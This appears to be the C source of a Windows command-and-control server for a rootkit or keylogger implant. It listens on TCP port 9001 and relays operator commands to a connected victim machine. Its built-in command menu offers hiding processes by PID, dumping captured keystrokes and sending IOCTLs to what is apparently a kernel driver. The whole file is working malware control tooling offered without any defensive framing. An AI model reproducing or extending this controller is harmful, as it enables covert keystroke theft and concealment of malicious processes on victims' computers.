#define _WINSOCK_DEPRECATED_NO_WARNINGS

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <winsock2.h>

#pragma comment(lib, "Ws2_32.lib")

#define PORT 9001
#define MAX_CLIENTS 1

void print_help() {
    printf("\nAvailable commands:\n");
    printf("  hide <PID>       - Hide a process by PID\n");
    printf("  dumpkeys         - Dump captured keylogger data\n");
    printf("  test             - Send test IOCTL\n");
    printf("  exit             - Close the connection and exit\n");
    printf("  help             - Show this help message\n");
}

int main() {
    WSADATA wsa;
    SOCKET server_socket, client_socket;
    struct sockaddr_in server, client;
    int c, recv_size;
    char client_response[1024];
    char command[512];

    printf("[*] Initializing Winsock...\n");
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        printf("[-] Failed. Error Code: %d\n", WSAGetLastError());
        return 1;
    }

    server_socket = socket(AF_INET, SOCK_STREAM, 0);
    if (server_socket == INVALID_SOCKET) {
        printf("[-] Could not create socket: %d\n", WSAGetLastError());
        return 1;
    }

    server.sin_family = AF_INET;
    server.sin_addr.s_addr = INADDR_ANY;
    server.sin_port = htons(PORT);

    if (bind(server_socket, (struct sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
        printf("[-] Bind failed with error code: %d\n", WSAGetLastError());
        closesocket(server_socket);
        return 1;
    }

    listen(server_socket, MAX_CLIENTS);
    printf("[+] Listening for incoming connections on port %d...\n", PORT);

    c = sizeof(struct sockaddr_in);
    client_socket = accept(server_socket, (struct sockaddr*)&client, &c);
    if (client_socket == INVALID_SOCKET) {
        printf("[-] accept failed with error code: %d\n", WSAGetLastError());
        closesocket(server_socket);
        return 1;
    }

    printf("[+] Client connected!\n");
    print_help();

    while (1) {
        printf("\n>> ");
        fgets(command, sizeof(command), stdin);
        command[strcspn(command, "\n")] = '\0'; // remove newline

        if (_stricmp(command, "help") == 0) {
            print_help();
            continue;
        }

        if (send(client_socket, command, strlen(command), 0) < 0) {
            printf("[-] Send failed\n");
            break;
        }

        if (_stricmp(command, "exit") == 0 || _stricmp(command, "close") == 0) {
            printf("[*] Closing connection.\n");
            break;
        }

        memset(client_response, 0, sizeof(client_response));
        recv_size = recv(client_socket, client_response, sizeof(client_response) - 1, 0);
        if (recv_size > 0) {
            client_response[recv_size] = '\0';
            printf("[<] Client says: %s\n", client_response);
        }
        else if (recv_size == 0) {
            printf("[-] Client disconnected.\n");
            break;
        }
        else {
            printf("[-] recv failed. Error code: %d\n", WSAGetLastError());
            break;
        }
    }

    closesocket(client_socket);
    closesocket(server_socket);
    WSACleanup();
    return 0;
}
